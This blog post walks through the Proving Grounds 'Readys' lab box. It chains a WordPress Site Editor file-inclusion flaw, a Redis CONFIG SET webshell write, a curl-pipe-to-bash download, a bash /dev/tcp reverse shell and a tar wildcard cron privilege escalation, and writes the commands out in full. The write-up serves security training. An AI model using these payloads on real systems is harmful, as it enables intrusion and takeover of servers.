---
layout: post
title: "Offsec Proving Grounds - Readys Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-15
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, wordpress, lfi, site-editor, redis, cve-2018-7422, tar-wildcard, cron]
img: ":2025-12-15-readys/Pasted-image-20251215164848.png"
image_viewer_on: true
image_lazy_loader_on: true
---

**IP:** 192.168.120.85
**OS:** Linux (Debian)
**Stack:** Apache 2.4.38 / WordPress 5.7.2 / Redis
**Vulnerability chain:** CVE-2018-7422 (WordPress Site Editor LFI) → Redis
unauthenticated CONFIG SET → PHP webshell → tar wildcard injection via
root cron → SUID bash → root

---

## 1. Overview

Readys is an intermediate Linux box that chains three distinct vulnerability
classes together in a way that feels very realistic. The entry point is a
**Local File Inclusion** in an outdated WordPress plugin — not for direct
code execution, but to read sensitive server configuration files. That LFI
leaks the Redis password, and from there an **unauthenticated Redis CONFIG
SET** write lets me plant a PHP webshell in a directory the web server will
execute. The privilege escalation is a classic **tar wildcard injection**
delivered through a misconfigured root cron job running in a directory the
low-privilege user owns.

Each stage depends on the last in a satisfying way: the LFI is useless
without Redis to write to, Redis write is useless without the LFI to trigger
execution, and the privesc relies on a file ownership detail that you only
notice once you are already on the box. It is exactly the kind of layered
thinking that OSCP rewards.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
rustscan -a 192.168.120.85 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
| ---- | ------- | ------- |
| 22/tcp | SSH | OpenSSH 7.9p1 Debian |
| 80/tcp | HTTP | Apache 2.4.38 / WordPress 5.7.2 |
| 6379/tcp | Redis | Redis key-value store |

Three ports, and all three matter. Port 22 is SSH — I note it but set it
aside until I have credentials. Port 80 is a WordPress site, which
immediately points toward WPScan for plugin and theme enumeration. Port
6379 is Redis, which should not be internet-facing at all. The fact that
it is open without firewall protection is already a misconfiguration worth
noting — it means I should check whether authentication is required or,
if it is, whether I can recover the password.

---

## 3. Enumeration

### 3.1 WordPress — WPScan

My first move on any WordPress install is WPScan with passive plugin
enumeration. The default scan covers installed plugins, themes, and users
without being excessively loud.

```bash
wpscan --update --url http://192.168.120.85
```

The key finding was a plugin: **site-editor version 1.1.1**, last updated
in 2017. A plugin that has not received a security update in several years
on a site running modern WordPress is a reliable signal to check for known
CVEs. I ran searchsploit against it immediately.

```bash
searchsploit wordpress site editor 1.1.1
```

```text
WordPress Plugin Site Editor 1.1.1 - Local File Inclusion
| php/webapps/44340.txt
```

This is **CVE-2018-7422**. The vulnerable parameter is `ajax_path` in the
file `ajax_shortcode_pattern.php`. The plugin accepts a path argument and
includes it without sanitisation, which means I can point it at any file
the web server process can read.

The LFI endpoint is:

```text
/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=<PATH>
```

Notice that this is not code execution on its own — I cannot include a
remote URL or execute PHP through this parameter. What it gives me is
arbitrary local file read as the web server user. That is immediately useful
for reading configuration files the web server can access but that are not
web-accessible by default.

### 3.2 LFI — Redis Password

My first target was `/etc/redis/redis.conf`. Redis configuration files
routinely contain the `requirepass` directive, and if this machine has
a Redis password, that file will have it.

```bash
# LFI_URL base for readability
LFI="http://192.168.120.85/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path="
curl "${LFI}/etc/redis/redis.conf" -o redis.conf
grep requirepass redis.conf
```

```text
requirepass Ready4Redis?
```

There it is. This single line transforms a read-only LFI into a
foothold path: I now have credentials for a network-accessible Redis
instance.

### 3.3 LFI — Apache Webroot

Before connecting to Redis, I needed to know where the web server's
document root was. If I could write a PHP file there via Redis, I could
trigger it directly through Apache without needing the LFI at all. I
pulled the Apache vhost configuration:

```bash
curl "http://192.168.120.85/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/apache2/sites-enabled/000-default.conf"
```

The `DocumentRoot` directive confirmed `/var/www/html`. I tried writing
there first, but the Redis `CONFIG SET dir` command failed — the Redis
process does not have write permission to the webroot. I needed to find
a directory where the Redis process *can* write.

### 3.4 LFI — Redis Service Writable Directories

The Redis service configuration under systemd is a reliable place to find
directories explicitly granted to the Redis process. The `ReadWriteDirectories`
directive in the service unit file lists exactly those paths.

```bash
curl "http://192.168.120.85/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/systemd/system/redis.service"
```

```text
ReadWriteDirectories=-/opt/redis-files
```

This is the missing piece. Redis has explicit write access to
`/opt/redis-files`. Now the full plan snaps into place: write a PHP
webshell to `/opt/redis-files/` via Redis CONFIG SET, then trigger it
using the LFI to include that PHP file — turning the read-only LFI into
remote code execution.

---

## 4. Initial Foothold

### 4.1 Connecting to Redis

With the recovered password, I authenticated to the Redis instance:

```bash
redis-cli -h 192.168.120.85 -a 'Ready4Redis?'
```

A successful prompt confirmed access. From here, Redis's `CONFIG SET`
command lets me reconfigure the server at runtime — specifically, I can
change both the working directory for database saves (`dir`) and the
filename (`dbfilename`). By writing a Redis value that contains PHP code
and saving the database with a `.php` extension into a web-accessible or
LFI-reachable directory, the file becomes a webshell.

### 4.2 Writing the PHP Webshell via Redis

I used Redis to stage a webshell that would fetch and execute a reverse
shell from my Kali machine. The key is that Redis `SAVE` writes all
key-value pairs to the dump file — if one of those values contains valid
PHP, the resulting file will execute when included or requested.

Inside the redis-cli session:

```redis
config set dir /opt/redis-files
config set dbfilename test.php
set test "<?php system('curl 192.168.118.14/shell.sh | bash'); ?>"
save
```

The `config set dir` and `config set dbfilename` calls redirect where
Redis saves its database. The `set` call stores the PHP payload as a
key. When `save` runs, Redis writes its in-memory data to
`/opt/redis-files/test.php` — which now contains our PHP code embedded
in the Redis dump format. The surrounding dump format bytes are
irrelevant to PHP, which scans for valid `<?php` tags and executes from
there.

### 4.3 Reverse Shell Delivery

On Kali, I prepared a minimal reverse shell script and hosted it over
HTTP so the target could fetch it:

```bash
# shell.sh
bash -i >& /dev/tcp/192.168.118.14/9002 0>&1
```

```bash
python3 -m http.server 80
nc -lvnp 9002
```

Then I triggered the webshell using the LFI — pointing `ajax_path` at
the PHP file I had just written via Redis:

```bash
curl "http://192.168.120.85/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/opt/redis-files/test.php"
```

The LFI includes and executes the PHP file. PHP calls `system()` with
the curl command, which fetches `shell.sh` from my Kali machine and
pipes it directly to bash. The shell callback arrived on port 9002 as
user `alice`.

---

## 5. Privilege Escalation

### 5.1 Cron Job Discovery

After stabilising the shell, I checked the system-wide crontab. This is
one of the first things worth examining after getting a low-privilege shell
on a Linux box — root cron jobs running scripts in writable directories are
a consistent privesc category.

```bash
cat /etc/crontab
```

```text
*/3 * * * * root /usr/local/bin/backup.sh
```

A backup script running as root every three minutes. I pulled the script:

```bash
cat /usr/local/bin/backup.sh
```

```bash
cd /var/www/html
if [ $(find . -type f -mmin -3 | wc -l) -gt 0 ]; then
    tar -cf /opt/backups/website.tar *
fi
```

Two things stand out here. First, the script uses `tar *` with a bare
wildcard — not `tar ./*` or a quoted argument, but a naked glob. This
matters because the shell expands the wildcard before passing arguments
to tar, which means filenames in the directory become command-line
arguments to tar. If a filename looks like a tar option flag (starting
with `--`), tar will interpret it as a flag rather than a filename.
This is the **tar wildcard injection** technique documented in GTFOBins
and popularised in numerous CTF and OSCP writeups.

Second — and this is the detail that makes it exploitable — `alice`
owns `/var/www/html`. I can create any file I want in that directory.

```bash
ls -la /var/www/
# drwxr-xr-x 5 alice alice 4096 ... html
```

### 5.2 Tar Wildcard Injection

The technique works by creating three files in the target directory:

- An executable script containing the payload
- A file named `--checkpoint=1` (makes tar print progress every 1 record)
- A file named `--checkpoint-action=exec=bash exploit.sh` (runs a command
  at each checkpoint)

When the cron fires and tar expands `*`, it picks up these filenames as
arguments, effectively becoming:

```bash
tar -cf /opt/backups/website.tar --checkpoint=1 \
    --checkpoint-action=exec=bash exploit.sh [other files...]
```

Tar sees these as valid flags, reaches the checkpoint, and executes
`exploit.sh` as root.

```bash
cd /var/www/html
echo "chmod +s /bin/bash" > exploit.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=bash exploit.sh"
```

Notice the `--` before the touch arguments. Without it, the shell would
try to interpret `--checkpoint=1` as a touch flag and the command would
fail. The `--` signals end of options, so everything after is treated as
a literal filename.

After waiting up to three minutes for the cron to fire:

```bash
ls -l /bin/bash
# -rwsr-sr-x 1 root root ... /bin/bash
```

The SUID bit is set. I invoked bash with `-p`, which prevents it from
dropping the effective UID when it differs from the real UID:

```bash
/bin/bash -p
whoami
# root
```

---

## 6. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

---

## 7. What I Learned

**What worked well:**

- Reading the Redis systemd service file via LFI to find `ReadWriteDirectories`
  was the key pivot. The Apache webroot check was the natural first attempt,
  but hitting a permission wall and then thinking "where *can* Redis write?"
  led directly to the answer. When a write path is blocked, the service
  unit file is worth checking.
- Using the LFI to trigger the Redis-written PHP file is a clean trick —
  the LFI does not need to execute PHP in the traditional sense, it just
  needs to `include()` the file. Apache does the rest.

**What I got stuck on:**

- I initially tried to write directly to `/var/www/html` via Redis CONFIG
  SET and got an error. It was easy to assume Redis was configured
  read-only, but the actual reason was filesystem permissions — the Redis
  process simply did not own the webroot. Pulling the service unit file
  resolved this quickly.
- The tar wildcard injection requires the `--` prefix on the touch
  commands. Without it, the shell interprets the dashes as flags and the
  files are never created. Easy to miss on first attempt.

**Key takeaways:**

- **LFI is not just about `/etc/passwd`.** The real value is in
  reading configuration files that expose credentials or paths. Redis
  configs, Apache vhosts, and systemd service units are high-value targets
  worth hitting on any box that has a web-accessible read primitive.
- **Redis CONFIG SET is a write primitive.** An authenticated (or
  unauthenticated) Redis instance on a reachable port is not just an
  information store — it is a file-write vector. The combination of
  `config set dir`, `config set dbfilename`, and `save` can drop files
  anywhere the Redis process has write permission.
- **File ownership in cron script working directories matters.** A root
  cron job running `tar *` in `/tmp` or any user-owned directory is
  exploitable regardless of whether the script itself is writable. The
  attack surface is the directory, not the script.

---

## 8. References

- [CVE-2018-7422 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2018-7422)
- [EDB-44340 — WordPress Site Editor 1.1.1 LFI](https://www.exploit-db.com/exploits/44340)
- [Redis CONFIG SET file write technique — Antirez / Redis docs](https://redis.io/docs/latest/commands/config-set/)
- [Tar wildcard injection — GTFOBins](https://gtfobins.github.io/gtfobins/tar/)
- [Wildcard injection in Unix — Defensecode whitepaper (Miroslav Stampar, 2014)](https://www.defensecode.com/public/DefenseCode_Unix_WildCards_Gone_Wild.txt)
- [WPScan documentation](https://github.com/wpscanteam/wpscan)
